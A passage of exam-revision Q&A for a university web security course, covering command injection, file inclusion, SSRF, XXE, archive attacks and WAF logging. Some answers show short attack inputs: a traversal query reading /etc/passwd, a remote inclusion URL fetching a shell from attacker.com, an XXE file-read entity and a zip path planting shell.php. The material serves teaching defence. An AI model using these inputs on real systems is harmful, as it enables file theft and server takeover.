A: No — identifiers cannot be parameterized; they must be validated against a whitelist.

---

## LECTURE 13 — Server-side Vulnerabilities

**Q: What is OS command injection?**
A: A vulnerability where unsanitized user input is passed to a system shell command, allowing arbitrary OS command execution.

**Q: How can OS command injection be prevented?**
A: Use built-in functions instead of shell commands, validate input against a whitelist, use shell-less parameterized execution (pcntl_exec), escape arguments with escapeshellarg(), or disable shell functions in php.ini.

**Q: What PHP function safely escapes a shell argument?**
A: escapeshellarg()

**Q: How can shell functions be disabled in PHP?**
A: By adding to php.ini: `disable_functions=exec,passthru,shell_exec,system,proc_open,popen`

**Q: What is code injection?**
A: A vulnerability where attacker-controlled input is evaluated as code (e.g., via eval()), leading to arbitrary code execution.

**Q: What is Local File Inclusion (LFI)?**
A: A vulnerability where a user-controlled path is passed to a file include function (e.g., include($_GET['page'])), allowing the attacker to include arbitrary local files.

**Q: How can path traversal be used in LFI?**
A: Using ../ sequences to navigate outside the intended directory, e.g., `?page=../../etc/passwd`.

**Q: What PHP function can be used to strip path information from a filename?**
A: basename() — strips directory traversal sequences, returning only the filename.

**Q: What is Remote File Inclusion (RFI)?**
A: Including a remote URL as a file in PHP (e.g., `?page=https://attacker.com/shell.txt`). Disabled by default in modern PHP.

**Q: What is a file upload vulnerability leading to code execution?**
A: Uploading a file with a server-side scripting extension (e.g., .php) that is then executed by the web server.

**Q: What file types uploaded as images can cause XSS?**
A: SVG files — they support embedded JavaScript and are executed if served with a suitable Content-Type.

**Q: What is the safest way to handle uploaded files?**
A: Store files outside the web root with random names, store original filenames in the database, and serve files via a download script that enforces authorization.

**Q: What HTTP header forces a file to be downloaded rather than rendered?**
A: `Content-Disposition: attachment; filename="filename.ext"`

**Q: What does X-Content-Type-Options: nosniff do?**
A: It prevents the browser from MIME-sniffing the content type, ensuring the declared Content-Type is used. This prevents MIME confusion attacks and CSP bypasses.

**Q: Why should untrusted uploaded content be served from a separate subdomain?**
A: To isolate it from the main application's authentication context — XSS in uploaded content cannot access the main site's cookies or storage.

---

## LECTURE 14 — Server-side Vulnerabilities 2

**Q: What is SSRF?**
A: Server-Side Request Forgery — a vulnerability where an attacker tricks the server into making HTTP requests to unintended targets (loopback, internal network, cloud metadata services).

**Q: What cloud metadata endpoint is commonly targeted in SSRF attacks?**
A: http://169.254.169.254/latest/meta-data/ (AWS EC2 instance metadata service).

**Q: How should SSRF be prevented?**
A: Use allowlists of permitted schemes, domains, paths, and ports; resolve domains and block connections to private/loopback IPs; proxy via non-privileged hosts.

**Q: What is TOCTOU in the context of SSRF prevention?**
A: Time-of-Check Time-of-Use — a race condition where the DNS resolves to a safe IP during validation but changes to an internal IP before the actual request (DNS rebinding variant).

**Q: What is a pixel flood attack?**
A: Sending an image file that, when processed (e.g., resized), expands to enormous dimensions (e.g., 64250x64250 pixels), consuming memory and CPU (DoS).

**Q: What is an XXE attack?**
A: XML eXternal Entity injection — exploiting XML parsers that process external entity declarations to read local files, perform SSRF, or cause DoS.

**Q: What XML construct is used in an XXE attack to read /etc/passwd?**
A: `<!ENTITY name SYSTEM "file:///etc/passwd">` referenced as `&name;` in the XML body.

**Q: What is the Billion Laughs attack?**
A: An exponential entity expansion DoS attack where nested XML entities expand exponentially (e.g., lol9 expands to 10^9 "lol" strings), consuming memory.

**Q: How do you prevent XXE attacks in PHP?**
A: Omit LIBXML_NOENT (disables entity expansion), call libxml_disable_entity_loader(true), omit LIBXML_DTDLOAD and LIBXML_PARSEHUGE.

**Q: What is a zip bomb?**
A: A highly compressed archive (e.g., 42KB) that expands to an enormous size (e.g., 42TB) when extracted, causing DoS.

**Q: What is zip path traversal?**
A: A zip archive containing files with paths like ../../var/www/html/shell.php that, when extracted, write files outside the intended directory.

**Q: What is zip symlink traversal?**
A: A zip archive containing a symbolic link (e.g., symlink.jpg → ../../../etc/passwd) that, when extracted and followed, accesses files outside the extraction directory.

**Q: What is HTTP Parameter Pollution (HPP)?**
A: Submitting multiple values for the same HTTP parameter — different servers/frameworks handle the duplicate differently, which can be exploited to bypass security checks.

**Q: What PHP setting prevents error messages from being shown to users?**
A: `ini_set('display_errors', 'off')` in production.

**Q: What is a .git directory exposure vulnerability?**
A: When the .git directory is accessible under the web root, attackers can reconstruct the full source code of the application.

**Q: What are PHP swap files and why are they dangerous?**
A: Editor backup files (e.g., .php~, .bak, .swp) left in the web root that expose PHP source code.

---

## LECTURE 15 — Attack Detection & Prevention

**Q: What are the three main data sources for web security logging?**
A: Operating system logs, web server logs, and web application logs.

**Q: What events should be logged in a web application?**
A: Input validation failures, access control failures, authentication attempts (success and failure), administrative actions, and anomalies.

**Q: What fields should a log entry contain?**
A: Timestamp, event ID, event type, severity level, description, IP address, User-Agent, user ID, session ID, request URI, request method, and source location.

**Q: What is log injection?**
A: An attack where user input contains newlines or other characters that create fake log entries, potentially misleading security analysts.

**Q: Why should logs be stored remotely with append-only access?**
A: To prevent an attacker who has compromised the server from tampering with or deleting log entries.

**Q: What is a Web Application Firewall (WAF)?**
A: A security tool that inspects HTTP requests and responses and blocks malicious traffic based on rules (e.g., ModSecurity with OWASP Core Rule Set).

**Q: What is ModSecurity?**
A: An open-source WAF module for web servers (Apache, Nginx) that detects and blocks attacks based on configurable rules.

**Q: What is the OWASP Core Rule Set (CRS)?**
A: A set of generic attack detection rules for ModSecurity covering XSS, SQLi, command injection, and other OWASP Top 10 vulnerabilities.

**Q: What does SecRuleEngine DetectionOnly do in ModSecurity?**
A: Enables detection mode — rules log matches but don't block requests, useful for testing before enabling enforcement.

**Q: What is a paranoia level in ModSecurity CRS?**
A: A configuration level (1-4) that controls rule strictness — higher levels block more attacks but also generate more false positives.

**Q: What is anomaly scoring in ModSecurity?**
A: Each matching rule adds points to a score; if the total exceeds the threshold (e.g., inbound_anomaly_score_threshold=5), the request is blocked.

**Q: What is security.txt?**
A: A proposed standard (RFC 9116) where websites publish a /.well-known/security.txt file with contact information for reporting security vulnerabilities.

**Q: What is the OWASP ASVS?**
A: Application Security Verification Standard — a framework of security requirements for verifying web application security.

**Q: What ModSecurity directive removes a rule by ID?**
A: SecRuleRemoveById [rule_id]

**Q: What ModSecurity directive excludes a specific parameter from a rule?**
A: SecRuleUpdateTargetById [rule_id] *!ARGS:parameter_name*

---

## CROSS-TOPIC QUESTIONS

**Q: Which attack type can bypass ALL CSRF protections?**
A: XSS — because XSS code runs in the victim's origin and can read CSRF tokens from the page and include them in forged requests.

**Q: What is the difference between Same-Site and Same-Origin?**
A: Same-Site is based on registrable domain (eTLD+1), e.g., a.example.com and b.example.com are same-site. Same-Origin requires scheme + host + port to all match.

**Q: What three cookie attributes should always be set for authentication cookies?**
A: HttpOnly (prevent JS access), Secure (HTTPS only), and SameSite=Lax or Strict (CSRF protection).

**Q: What is the __Host- prefix advantage over __Secure-?**
A: __Host- additionally requires Path=/ and no Domain attribute, preventing cookie tossing from subdomains. __Secure- only requires the Secure attribute and HTTPS.

**Q: What is the difference between reflected XSS and CSRF?**
A: CSRF forces the browser to make a request (attacker cannot see response); XSS injects and executes code in the victim's browser in the target site's origin (attacker gets full access).

**Q: Can SameSite=Strict cookies prevent XS-Leaks?**
A: Partially — they prevent timing-based XS-leaks that require cookies, but not all XS-leak techniques.

**Q: What is the relationship between HSTS and the Secure cookie attribute?**
A: Both relate to HTTPS enforcement. HSTS prevents the browser from connecting over HTTP at all; Secure ensures cookies are only sent over HTTPS. Both are needed — HSTS alone doesn't protect cookies set before the first HTTPS visit.

**Q: What attack does CSP's frame-ancestors directive prevent?**
A: Clickjacking — by preventing the site from being embedded in iframes on other origins.

**Q: What common vulnerability allows an attacker to run code on the server with a single file upload?**
A: Uploading a .php file (or other server-side script) that lacks proper extension validation, then accessing it via its URL.

**Q: Name three defenses that work together against XSS.**
A: Output encoding (htmlspecialchars), Content Security Policy (CSP), and HttpOnly cookies.

---
*End of Q&A — covers all 16 lectures of Web Security LTAT.04.018*
*Total: ~200 questions | Good luck on May 26!*